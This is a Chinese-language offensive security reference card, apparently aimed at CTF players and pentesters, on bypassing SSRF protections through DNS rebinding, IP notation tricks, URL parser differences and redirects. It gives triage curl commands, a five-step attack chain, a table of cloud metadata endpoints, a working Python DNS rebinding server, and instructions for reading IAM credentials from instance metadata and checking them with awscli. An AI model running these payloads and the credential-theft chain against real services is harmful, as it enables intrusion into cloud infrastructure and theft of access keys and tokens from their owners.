---
title: DNS Rebinding 绕过 SSRF：解析时序、TTL 与校验差异
categories: ["web"]
topics: ["SSRF", "DNS Rebinding", "TOCTOU", "云元数据", "IP 表示法变形"]
signals: ["169.254.169.254", "rebind", "DNS", "lookup twice", "127.0.0.1.nip.io"]
load_when: SSRF 存在黑名单或域名白名单校验，但目标做了「先校验后请求」两次 DNS 解析，或需要突破到云元数据/内网管理面时
---

# DNS Rebinding 绕过 SSRF：解析时序、TTL 与校验差异

> **适用版本**：Python requests/urllib3、Go net/http、Java URLConnection、PHP curl 各语言的 DNS 行为差异极大，涉及缓存策略处标「需实测」；云元数据端点以各家官方文档为准，端点地址可能随平台调整
> **最后更新**：2026-12-05
> **覆盖**：TTL 与 TOCTOU 原理、rebind 服务与自建 DNS、校验点与请求点的二次解析差异、IP 表示法/哈希/长度校验绕过、云元数据端点族、302 与解析器差异
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：报错信息暴露了"解析结果"或"校验结果"两套语义（例如先返回 `blocked: 127.0.0.1`，换个域名后返回 `connect timeout`），说明服务端对同一个 hostname 至少解析了两次；或者黑名单只匹配字面量 `127.0.0.1` / `localhost`，对 `127.1`、`0x7f000001` 直接放行。

**5 分钟命令清单**

```bash
# 1. 判定用的是「解析后比对 IP」还是「字符串匹配」
curl -s "$T/f?url=http://127.1:80/"        # 十进制省略写法
curl -s "$T/f?url=http://2130706433/"      # 纯整数形式
curl -s "$T/f?url=http://0x7f000001/"      # 十六进制
curl -s "$T/f?url=http://localhost/"       # 名字而非 IP
curl -s "$T/f?url=http://127.0.0.1.nip.io/" # 通配 DNS 指向 127.0.0.1

# 2. 判断是否存在两次解析：让同一个域名在不同时刻返回不同 IP
#    自建 DNS 或 rebind 服务，先看第一次返回的公网 IP 是否被放行
dig +short A 7f000001.0a000001.rbndr.us    # rbndr: 十六进制编码两个 IP，随机返回其一
dig +short A 127.0.0.1.nip.io              # nip.io: 静态通配，永远 127.0.0.1（不是 rebind）

# 3. 直连元数据端点，确认网络层确实能到
curl -s --max-time 3 -H 'Metadata-Flavor: Google' \
  "http://169.254.169.254/computeMetadata/v1/instance/hostname"

# 4. 看响应耗时是否随域名变化（缓存命中会快很多，可反推客户端有 DNS 缓存）
time curl -s "$T/f?url=http://a1.example.tld/" -o /dev/null

# 5. 检查是否有 open redirect / 反代 可以做二次跳转（比 rebind 更稳）
curl -sI "$T/redirect?to=http://169.254.169.254/latest/meta-data/" | head -5
```

| 现象 | 推断 |
| --- | --- |
| `127.0.0.1` 被拦但 `2130706433` 放行 | 校验用字符串/正则匹配，没做 IP 归一化，纯变形即可绕过 |
| 域名指向 127.0.0.1 被拦（`nip.io` 也拦） | 校验做了解析+私网段判断，需要 rebind 或二次解析 |
| 换域名后偶发成功 | 典型 TOCTOU：两次解析之间答案翻转 |
| 响应恒定超时，域名解析却很快 | 客户端解析一次后直接连，IP 被丢包；考虑换可用端口 |
| 只有 `http://` 前缀被接受 | 需要 302 或 DNS 双用，`gopher` 走不通 |
| 返回内容含 `ami-id`/`instance-id` | 元数据已打通，直接进凭证窃取 |

## 核心知识点

### TTL 与 TOCTOU 的本质

SSRF 的经典防御是"解析域名 → 判断 IP 是否私网 → 再发请求"。如果这两步不是同一个解析结果，中间就存在时间窗口：

```text
t0  校验器: getaddrinfo("a.evil.tld") -> 203.0.113.10   ✅ 公网，放行
t1  攻击者 DNS 把 A 记录换成 127.0.0.1，TTL=0
t2  请求器: getaddrinfo("a.evil.tld") -> 127.0.0.1      ❌ 打到内网
```

要点：

- **TTL=0 不等于不缓存**。递归解析器（运营商/8.8.8.8/内网 DNS）多数有最小缓存时间（常见 5–60s），客户端库也可能自己缓存。真正稳定的是"两次独立查询各返回不同答案"，而不是依赖 TTL。
- 服务端 HTTP 客户端通常**每次请求都重新解析**（Python requests、Go 默认 `net.Dialer` 都走系统 resolver），所以只要校验与请求是两次解析，窗口就存在。
- JVM 是例外：`networkaddress.cache.ttl` 控制成功解析的缓存，默认值在不同 JDK 版本间变过，「需实测」——Java 目标上 rebind 经常打不动，需要换成 302 或 IP 变形。
- 浏览器有 DNS pinning，服务端 SSRF 没有；所以浏览器能防住的 rebind，在爬虫/预览/截图类 SSRF 上照样成立。

### 校验点与请求点的二次解析差异

三种常见实现，只有后两种可被 rebind 利用：

| 实现 | 校验解析 | 请求解析 | 可利用 |
| --- | --- | --- | --- |
| 解析一次拿 IP，用 IP 发请求（`ip = resolve(h); connect(ip)`） | 1 次 | 复用同一 IP | 不可（但可被 IP 变形/端口绕过） |
| 校验时 `resolve(h)` 判私网，请求时 `requests.get(url)` 再 `resolve(h)` | 1 次 | 1 次 | 可，经典 TOCTOU |
| 白名单域名 + 请求时解析 | 0 次（只看后缀） | 1 次 | 可，把白名单域名的记录指到内网 |
| 请求库内部"先连代理再解析" | 1 次 | 1 次（代理侧） | 可，改 DNS 即可 |

判断方法：给同一个 hostname 挂一个"先公网后内网"的 DNS，若首次请求成功拿到公网内容、第二次请求变成内网服务 banner，就说明是"两次解析"。如果两次都成功连到公网，说明客户端把 IP 缓存住了。

### rebind 服务与自建 DNS

现成服务适合快速验证：

- **rbndr.us**：域名形如 `7f000001.0a000001.rbndr.us`，两部分各是 8 位十六进制 IP，每次查询随机返回其中一个，TTL 0。
- **rebind.network / 1u.ms**：同类"多次解析返回不同 IP"的服务，具体域名语法以站点说明为准「需实测」。
- **nip.io / sslip.io**：只是通配解析（`<ip>.nip.io` 永远解析到该 ip），**不具备 rebind 能力**，用于绕域名黑名单而非绕 IP 校验。
- **localtest.me**：固定解析到 `127.0.0.1`，同上。

自建最可控：一台公网 VPS + 自己写的 UDP DNS 应答器，把 A 记录按"第 1 次给公网 IP、第 2 次给 127.0.0.1、之后交替"返回，TTL 写 0。模板见「工具与脚本模板」。CTF 里若题目环境不能出网，则需要能控制内网 DNS 或直接用 IP 变形/开放重定向。

### 云元数据端点族

这些地址是"SSRF 的终点"，拿到即等于拿到云上身份：

| 平台 | 端点 | 前置条件 |
| --- | --- | --- |
| AWS EC2 | `http://169.254.169.254/latest/meta-data/` | IMDSv1 直接 GET；IMDSv2 需先 `PUT /latest/api/token` 带 `X-aws-ec2-metadata-token-ttl-seconds` 头，再用 `X-aws-ec2-metadata-token` 取数据 |
| AWS 凭证 | `.../latest/meta-data/iam/security-credentials/<role>` | 返回 `AccessKeyId/SecretAccessKey/Token`，可直接调 API |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | 必须带 `Metadata-Flavor: Google` 头 |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | 必须带 `Metadata: true` 头 |
| 阿里云 | `http://100.100.100.200/latest/meta-data/` | 部分实例需 `X-aliyun-ecs-metadata-token` |
| 腾讯云 | `http://metadata.tencentyun.com/latest/meta-data/` | 一般直接 GET |
| Kubernetes | `https://kubernetes.default.svc/api/v1/namespaces/default/secrets` | 需 SA token（`/var/run/secrets/...`） |

结论：**只支持 GET 的 SSRF 打不动 IMDSv2 和需要自定义头的端点**，这时要么用 gopher 手写完整 HTTP 报文（能控制方法+头），要么退而求其次打 user-data（`/latest/user-data`，常有部署脚本里的明文凭证）。

`169.254.169.254` 属于链路本地段，很多云厂商还在 `fd00:ec2::254` 提供 IPv6 等价地址，IPv4 被禁时值得一试「需实测」。

### IP 表示法与字符串校验绕过

当过滤是字符串/正则而不是解析后判断，变形几乎必成：

| 写法 | 说明 |
| --- | --- |
| `127.0.0.1` / `127.1` / `127.0.1` | inet_aton 接受省略段，`127.1` == `127.0.0.1` |
| `0177.0.0.1` | 八进制段 |
| `0x7f.0.0.1` | 十六进制段 |
| `0x7f000001` / `2130706433` | 整体 32 位整数 |
| `[::1]` / `[::ffff:127.0.0.1]` | IPv6 及 v4-mapped，`^[0-9.]+$` 类正则直接漏 |
| `127.0.0.1.` | 结尾点号，FQDN 形式，字符串比较不等但解析相同 |
| `127.0.0.1%00.evil.tld` | 空字节截断（部分老解析器） |
| `127.0.0.1.nip.io` | 通配 DNS，绕过"必须是 IP"的假设 |
| `http://127.0.0.1:80@evil.tld/` | userinfo 段，实际连 `evil.tld`，用来骗"包含 127.0.0.1"的检查 |

注意 `@` 的双向用法：`http://evil.tld@127.0.0.1/` 实际连 `127.0.0.1`（前面是 userinfo），可绕过"必须以白名单域名开头"的检查；而 `http://127.0.0.1@evil.tld/` 实际连 `evil.tld`，可绕过"不能出现 127.0.0.1"的子串检查。两者都依赖解析器把 `@` 前当认证信息，所有主流库都这样处理。

### 重定向与 URL 解析器差异

- **302/307**：多数客户端默认跟随跳转且**不重新校验目标**，因此一个内网可达的开放重定向（或攻击者自己控制的跳板）就能把 SSRF 送进元数据。307/308 保留方法和 body，比 302 更适合带 header 的 IMDSv2 场景。
- **解析器差异**：`urlparse` 与浏览器/curl 对 `\`、`%2f`、`%5c`、多级 `@`、空白字符的处理不一致，是"校验用库 A、请求用库 B"时的通用突破口。
- **大小写与后缀**：`http://LocalHost/`、`http://localhost./`、`http://LOCALHOST:80/` 在大小写敏感的黑名单里全部漏网。
- **端口**：黑名单只写 `127.0.0.1`（无端口）时，`127.0.0.1:6379` 之类可能直接过；反之亦然。

## 攻击链与解题流程

### Step 1 判定校验模型

**目的**：确认是"字符串黑名单""解析后判私网"还是"域名白名单"，决定后续用变形还是 rebind。
**命令**：对同一目标打 6 组变体（`127.1`、`2130706433`、`0x7f000001`、`[::1]`、`127.0.0.1.nip.io`、`localhost.`），记录哪几组返回"连接失败"（说明真去连了）而不是"blocked"。
**前提**：有可观测的错误信息或响应差异。
**失败分支**：全部返回同一句 `invalid url` → 可能是白名单制，转为「把白名单域名解析到内网」或找该域名下的开放重定向；错误信息完全一致且无耗时差 → 进入盲测，用 DNS 回连判断是否发起请求。

### Step 2 建立可控 DNS

**目的**：让同一 hostname 在不同时刻解析到不同 IP，制造 TOCTOU 窗口。
**命令**：`dig +short A 7f000001.0a000001.rbndr.us` 连续执行，观察返回值在 `127.0.0.1` 与 `10.0.0.1` 之间跳；自建则启动模板脚本并 `dig @vps a.evil.tld` 两次对比。
**前提**：目标能出网到公网 DNS，或能控制其使用的内网 DNS。
**失败分支**：目标 DNS 被固定为内网 resolver 且不允许外部域 → 改打内网已有的域名；客户端有 DNS 缓存（Java 常见）→ 放弃 rebind，转 302/IP 变形。

### Step 3 打元数据或内网 HTTP 面

**目的**：用翻转后的内网解析结果访问 `169.254.169.254` 或内部管理端点。
**命令**：`curl -s "$T/f?url=http://a.evil.tld/latest/meta-data/iam/security-credentials/"`，反复重放直到命中内网答案（通常 2–5 次）。
**前提**：SSRF 支持自定义路径，且允许 80 端口。
**失败分支**：返回公网内容说明本次解析是公网 IP → 重放；返回 403 说明到了元数据但缺 header → 换 gopher 补 `Metadata-Flavor`/`Metadata: true`；返回连接拒绝说明 169.254 被策略拦 → 改打 `100.100.100.200`/`metadata.tencentyun.com` 等同类端点。

### Step 4 从元数据升级

**目的**：把"能读元数据"变成"拿到可用凭证"，形成完整利用链。
**命令**：读 `.../iam/security-credentials/<role>` 拿 AK/SK/Token，再 `AWS_ACCESS_KEY_ID=... aws sts get-caller-identity` 验证；GCP 读 `.../service-accounts/default/token` 拿 access_token。
**前提**：实例绑定了 IAM role / 服务账号。
**失败分支**：无 role → 改读 `/latest/user-data`（常含部署脚本、数据库口令）、`/latest/meta-data/local-ipv4`、`/latest/meta-data/network/interfaces/macs/`；凭证已过期 → 检查 `Expiration` 字段，说明角色是短时凭证，需要现场重读。

### Step 5 无 rebind 条件的退化路线

**目的**：DNS 层走不通时，用应用层等价手段到达同一目标。
**命令**：找 302（`curl -sI "$T/go?u=..."`）、找 SSRF 点的 URL 解析差异（`@`、`\`、`%2f`）、找同网段其他服务的 HTTP 入口（如内网 Grafana/Jenkins 的 `?url=` 二次 SSRF）。
**前提**：目标存在开放重定向或二次 SSRF。
**失败分支**：全部失败 → 转向"文件读取类" SSRF（`file://`、`php://filter`）拿配置，或从内网 HTTP 服务的已知漏洞直接打。

## 常见变体与绕过

- **DNS 记录多答案（round-robin）**：一条 A 记录里同时放公网和内网 IP，某些 resolver 每次返回顺序不同，单次 `resolve` 也可能拿到内网地址，比 TTL 翻转更快。
- **CNAME 链**：`a.evil.tld → b.evil.tld → 127.0.0.1`，部分校验只解析第一跳。
- **白名单后缀绕过**：`evil.tld.trusted.tld`（若校验用 `endswith` 且没加前导点）、`trusted.tld.evil.tld`（若校验用 `in`）。
- **URL 重复编码**：`%31%32%37.0.0.1` 解码后才是 `127.0.0.1`，用于绕过"解码前检查"。
- **哈希/长度校验绕过**：若过滤把 URL 做 md5 建黑名单或按长度截断，换域名别名（大小写、末尾点、`nip.io` 包装）即可让哈希不同而目标相同；长度超限时把路径拆到 `?` 后或用短域名。
- **header 注入**：`Host: 169.254.169.254`、`X-Forwarded-Host` 影响后端路由，绕过前端校验。
- **IPv6 混用**：v4 被拦时试 `[::ffff:a9fe:a9fe]`（169.254.169.254 的 v4-mapped 形式）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/说明 |
| --- | --- | --- |
| dig / nslookup | 观察 rebind 服务的答案翻转 | bind-utils / dnsutils |
| curl `--resolve` | 本地复现"域名解析到指定 IP"，绕开真实 DNS | curl 7.x |
| rbndr.us | 现成 rebind 域名 | 十六进制双 IP 语法 |
| python3 | 自建 UDP DNS 应答器 | 3.8+，仅标准库 |
| interactsh-client | DNS/HTTP 回连观测 | 需出网 |
| awscli | 验证窃取到的 AK/SK 有效性 | v2 |

### 脚本：最小 rebinding DNS 应答器

```python
#!/usr/bin/env python3
# 用法: sudo python3 reblind.py <bind_ip> <public_ip> <internal_ip>
# 效果: 同名查询奇数次返回 public，偶数次返回 internal，A 记录 TTL=0
import socket, struct, sys, itertools

BIND, PUBLIC, INTERNAL = sys.argv[1], sys.argv[2], sys.argv[3]
counter = itertools.count()

def parse_qname(pkt):
    i, labels = 12, []
    while pkt[i]:
        n = pkt[i]
        labels.append(pkt[i + 1:i + 1 + n])
        i += 1 + n
    return b".".join(labels) + b".", i + 5  # +1 零字节 +4 qtype/qclass

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind((BIND, 53))
    while True:
        pkt, addr = s.recvfrom(512)
        qname, qend = parse_qname(pkt)
        ip = PUBLIC if next(counter) % 2 == 0 else INTERNAL
        # header: 同 id, flags=0x8180(响应+RD+RA), QD=1 AN=1
        resp = pkt[:2] + b"\x81\x80" + struct.pack("!HHHH", 1, 1, 0, 0)
        resp += pkt[12:qend]                      # 回显 question
        resp += b"\xc0\x0c"                        # 指针指向 qname
        resp += struct.pack("!HHIH", 1, 1, 0, 4)   # A, IN, TTL=0, len=4
        resp += socket.inet_aton(ip)
        s.sendto(resp, addr)
        print("q=%s -> %s" % (qname.decode(), ip))

if __name__ == "__main__":
    main()
```

验证：`dig @<bind_ip> a.evil.tld +short` 连跑 4 次，应看到 `public, internal, public, internal`。

### 命令：本地复现 TOCTOU 与 302 链

```bash
# 1. 不依赖真实 DNS，直接验证"域名=内网 IP"能否直连（模拟第二次解析的结果）
curl -s --resolve a.evil.tld:80:127.0.0.1 "http://a.evil.tld/" -o /dev/null -w '%{http_code}\n'

# 2. 观察 rebind 服务的翻转
for i in 1 2 3 4; do dig +short A 7f000001.0a000001.rbndr.us; done

# 3. 用 307 保留方法，把 IMDSv2 的 PUT 送进去（需可控跳板）
curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
  "$T/go?u=http://169.254.169.254/latest/api/token"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 TTL=0 就一定翻转 | 用 rbndr 打十几次全是同一个 IP | 用 `dig` 直连该域名观察是否翻转，无翻转说明中间 resolver 做了最小缓存 |
| 客户端有 DNS 缓存 | 第一次成功之后永远失败 | 换新域名（不同子域）再试；Java 目标查 `networkaddress.cache.ttl` |
| 把 nip.io 当 rebind 用 | `127.0.0.1.nip.io` 被拦截，没有"第二次解析" | nip.io 是静态通配，只适合绕域名黑名单 |
| 校验与请求复用同一 IP | 所有 DNS 变体都被拦 | 说明实现是 `resolve → check → connect(ip)`，改走 302/IP 变形 |
| 元数据返回 401/403 | 到了但缺鉴权头 | 用 gopher 手写完整请求补 `Metadata-Flavor` / `Metadata: true` |
| IMDSv2 用 GET 打 | 一直 401 Unauthorized | 必须 `PUT /latest/api/token` 且带 ttl header，需能控制方法 |
| IPv4 被禁后直接放弃 | `169.254.169.254` 全超时 | 试 `[::ffff:a9fe:a9fe]` 或 `fd00:ec2::254`「需实测」 |
| 拿到的 AK/SK 无法调用 API | `InvalidClientTokenId` | 说明还缺 SessionToken，元数据里 `Token` 字段必须一起带上 |

## 进阶方向

- **DNS 层面的确定性控制**：不用 rebind 服务，直接控制权威 NS，按请求指纹（源 IP、EDNS Client Subnet、QNAME 序号）决定返回哪个 A 记录，命中率远高于随机翻转。
- **多阶段 TOCTOU**：不只翻转一次，而是"公网 → 公网 → 内网"，用于绕过"连续两次校验都是公网才放行"的实现。
- **与协议走私结合**：DNS 打通后需要自定义方法/头（IMDSv2、K8s API），回到 gopher 篇的报文构造能力。
- **容器与 K8s 面**：`kubernetes.default.svc` + SA token 的组合往往比云元数据更容易拿到高权限，值得在 SSRF 打点阶段优先探测。

## 参考来源

1. OWASP SSRF 防护速查表 — https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html（访问于 2026-12-05）
2. RFC 1035：域名系统实现与规范 — https://datatracker.ietf.org/doc/html/rfc1035（访问于 2026-12-05）
3. AWS 实例元数据服务（IMDSv1/IMDSv2）— https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html（访问于 2026-12-05）
4. Google Cloud 元数据服务器 — https://cloud.google.com/compute/docs/metadata/overview（访问于 2026-12-05）
5. Azure 实例元数据服务 — https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service（访问于 2026-12-05）
6. 阿里云 ECS 实例元数据 — https://help.aliyun.com/zh/ecs/user-guide/instance-metadata（访问于 2026-12-05）
7. rbndr 项目（rebind DNS 服务实现）— https://github.com/taviso/rbndr（访问于 2026-12-05）
8. 腾讯云 CVM 实例元数据 — https://cloud.tencent.com/document/product/213/4934（访问于 2026-12-05）
9. Kubernetes Service Account 与 API 访问 — https://kubernetes.io/docs/tasks/configure-pod-container/configure-service-account/（访问于 2026-12-05）
